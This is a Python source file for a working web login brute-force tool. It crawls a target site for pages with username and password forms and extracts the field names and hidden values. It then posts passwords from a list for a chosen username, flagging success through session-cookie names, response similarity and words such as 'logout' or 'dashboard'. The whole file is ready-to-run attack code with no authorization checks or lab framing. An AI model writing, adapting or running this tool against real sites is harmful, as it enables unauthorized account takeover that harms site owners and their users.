# backend_bruteforce.py
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse
import difflib, hashlib, time

USER_AGENT = "BruteForceTool/1.0"
TIMEOUT = 12
session = requests.Session()
session.headers.update({"User-Agent": USER_AGENT})

def normalize_url(u: str) -> str:
    if not u:
        return u
    u = u.strip()
    if not urlparse(u).scheme:
        u = "http://" + u
    return u.rstrip("/")

def crawl_for_login(base_url: str, max_depth: int = 2, max_pages: int = 200, logger=print, verbose: bool = False):
    """
    Crawl base_url and return pages that look like login/signup pages.
    Returns a list of candidate URLs.
    """
    base_url = normalize_url(base_url)
    parsed_base = urlparse(base_url)
    allowed_host = parsed_base.hostname or ""
    visited = set()
    to_visit = [base_url]
    found = set()
    pages_seen = 0
    depth = 0

    if verbose:
        logger(f"[*] Starting crawl: {base_url}")

    while to_visit and pages_seen < max_pages and depth < max_depth:
        next_level = []
        for url in to_visit:
            url = url.rstrip("/")
            if url in visited or pages_seen >= max_pages:
                continue
            visited.add(url)
            pages_seen += 1
            try:
                r = session.get(url, timeout=TIMEOUT)
            except Exception:
                continue
            if r.status_code != 200:
                continue
            soup = BeautifulSoup(r.text or "", "html.parser")
            # detect login-like forms
            for form in soup.find_all("form"):
                input_names = [(inp.get("name") or "").lower() for inp in form.find_all("input")]
                input_types = [(inp.get("type") or "").lower() for inp in form.find_all("input")]
                has_user_like = any(
                    any(k in n for k in ("user", "uname", "login", "email")) or (t in ("text","email"))
                    for n,t in zip(input_names, input_types)
                )
                has_pass_like = any((("pass" in n) or (t=="password")) for n,t in zip(input_names, input_types))
                if has_user_like and has_pass_like:
                    action = form.get("action") or url
                    action_url = urljoin(url, action)
                    found.add(action_url)
                    found.add(url)
                    break
            # collect same-host links
            for a in soup.find_all("a", href=True):
                link = urljoin(url, a["href"])
                parsed = urlparse(link)
                if not parsed.hostname:
                    continue
                host = parsed.hostname.lower()
                if host == allowed_host or host.endswith("." + allowed_host):
                    link = link.split("#",1)[0].rstrip("/")
                    if link not in visited:
                        next_level.append(link)
            if verbose and url not in found:
                logger(f"[*] Visited: {url}")
        # dedupe next_level
        to_visit = []
        seen = set()
        for l in next_level:
            if l not in seen:
                seen.add(l)
                to_visit.append(l)
        depth += 1

    # fallback: check base_url itself
    if not found:
        try:
            r = session.get(base_url, timeout=TIMEOUT)
            soup = BeautifulSoup(r.text or "", "html.parser")
            if soup.find("form"):
                found.add(base_url)
        except Exception:
            pass

    results = sorted(found)
    logger(f"[+] Found {len(results)} candidate page(s).")
    for p in results:
        logger(f"    - {p}")
    return results

def extract_form_details(page_url: str):
    """Return list of login-like forms with action, user_field, pass_field, hidden fields."""
    try:
        r = session.get(page_url, timeout=TIMEOUT)
    except Exception:
        return []
    if r.status_code != 200:
        return []
    soup = BeautifulSoup(r.text or "", "html.parser")
    forms = []
    for form in soup.find_all("form"):
        inputs = form.find_all("input")
        user_field = None; pass_field = None; hidden = {}
        for inp in inputs:
            name = inp.get("name")
            if not name: continue
            itype = (inp.get("type") or "text").lower()
            lname = name.lower()
            if itype == "hidden":
                hidden[name] = inp.get("value","")
            if not pass_field and (itype=="password" or "pass" in lname):
                pass_field = name
            if not user_field and (itype in ("text","email") or any(k in lname for k in ("user","uname","login","email"))):
                user_field = name
        if pass_field and not user_field:
            for inp in inputs:
                name = inp.get("name")
                if not name: continue
                if (inp.get("type") or "text").lower() != "password":
                    user_field = name; break
        action = form.get("action") or page_url
        action = urljoin(page_url, action)
        if user_field and pass_field:
            forms.append({"action": action, "user_field": user_field, "pass_field": pass_field, "hidden": hidden, "form": form})
    return forms

# compact brute_force (keeps attempts/results)
def _similarity_ratio(a,b):
    a_snip = (a or "")[:8192]; b_snip = (b or "")[:8192]
    if not a_snip and not b_snip: return 1.0
    return difflib.SequenceMatcher(None,a_snip,b_snip).ratio()

def _response_contains_login_form(html):
    soup = BeautifulSoup(html or "", "html.parser")
    for f in soup.find_all("form"):
        for inp in f.find_all("input"):
            if (inp.get("type") or "").lower()=="password" or "pass" in (inp.get("name") or "").lower():
                return True
    return False

def brute_force(action_url, username, passwords, user_field, pass_field, hidden_fields=None, delay=1.0, max_attempts=None, logger=print, stop_on_first_confirmed=True, protected_url=None):
    hidden_fields = hidden_fields or {}
    results=[]; attempts=0
    baseline=""
    try:
        r0 = session.get(action_url, timeout=TIMEOUT); baseline = r0.text or ""
    except Exception:
        baseline=""
    def _has_auth_cookie(resp):
        try:
            for c in resp.cookies:
                n = getattr(c,"name","") or ""
                if any(k in n.lower() for k in ("session","sess","auth","login","token","sid","php","jwt")):
                    return True,n
        except Exception:
            pass
        hdr = (resp.headers.get("set-cookie") or "").lower()
        if any(k in hdr for k in ("session","sess","auth","login","token","sid","php","jwt")):
            return True,hdr.split(";")[0]
        return False,None

    for p in passwords:
        attempts += 1
        if max_attempts and attempts>max_attempts:
            logger(f"[Brute] Reached max attempts ({max_attempts})."); break
        payload = dict(hidden_fields); payload.update({user_field: username, pass_field: p})
        logger(f"[Brute] Trying {username}:{p} -> POST {action_url} (fields: {user_field},{pass_field})")
        try:
            r = session.post(action_url, data=payload, headers={"Referer": action_url,"User-Agent": USER_AGENT}, timeout=TIMEOUT, allow_redirects=True)
        except Exception as e:
            logger(f"[{attempts}] ERROR: {e}"); results.append(f"[{attempts}] ERROR: {e}"); time.sleep(delay); continue
        body = r.text or ""; sim = _similarity_ratio(baseline, body); login_form = _response_contains_login_form(body)
        indicators = ("logout","sign out","welcome","dashboard","my account","profile","account")
        body_indicators = any(k in body.lower() for k in indicators) or (username.lower() in (body or "").lower())
        has_cookie,name = _has_auth_cookie(r)
        if has_cookie:
            msg = f"[{attempts}] CONFIRMED SUCCESS: {username}:{p} -- auth-cookie:{name}"; logger(msg); results.append(msg)
            if stop_on_first_confirmed: return results
            else: continue
        if sim < 0.90 and body_indicators and not login_form:
            msg = f"[{attempts}] POSSIBLE SUCCESS: {username}:{p} -- sim={sim:.2f}"; logger(msg); results.append(msg)
            if stop_on_first_confirmed: return results
            else: continue
        redirected = bool(getattr(r,"history",None))
        if redirected:
            msg = f"[{attempts}] FAIL (redirect only): {username}:{p}"; logger(msg); results.append(msg); time.sleep(delay); continue
        msg = f"[{attempts}] FAIL: {username}:{p}"; logger(msg); results.append(msg); time.sleep(delay)
    results.append("[-] Password not found in wordlist.")
    return results
